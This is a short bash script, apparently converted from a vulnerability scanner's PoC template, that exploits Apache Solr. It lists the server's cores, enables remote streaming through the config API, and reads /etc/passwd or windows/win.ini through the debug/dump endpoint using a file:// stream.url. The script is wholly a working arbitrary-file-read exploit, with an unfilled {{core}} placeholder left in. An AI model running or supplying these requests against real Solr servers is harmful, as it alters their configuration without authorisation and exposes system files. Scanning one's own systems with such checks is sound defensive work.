#!/bin/bash
# Converted from pocs\solr-fileread.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/solr/admin/cores?indexInfo=false&wt=json"

echo "Using ./bin/httpie.exe to run rule linux1..."
./bin/httpie.exe POST "$1/solr/{{core}}/config" "{\"set-property\" : {\"requestDispatcher.requestParsers.enableRemoteStreaming\":true}}
"

echo "Using ./bin/httpie.exe to run rule linux2..."
./bin/httpie.exe POST "$1/solr/{{core}}/debug/dump?param=ContentStreams" "Content-Type:application/x-www-form-urlencoded" "stream.url=file:///etc/passwd
"

echo "Using ./bin/httpie.exe to run rule windows0..."
./bin/httpie.exe GET "$1/solr/admin/cores?indexInfo=false&wt=json"

echo "Using ./bin/httpie.exe to run rule windows1..."
./bin/httpie.exe POST "$1/solr/{{core}}/config" "{\"set-property\" : {\"requestDispatcher.requestParsers.enableRemoteStreaming\":true}}
"

echo "Using ./bin/httpie.exe to run rule windows2..."
./bin/httpie.exe POST "$1/solr/{{core}}/debug/dump?param=ContentStreams" "Content-Type:application/x-www-form-urlencoded" "stream.url=file:///c://windows/win.ini
"
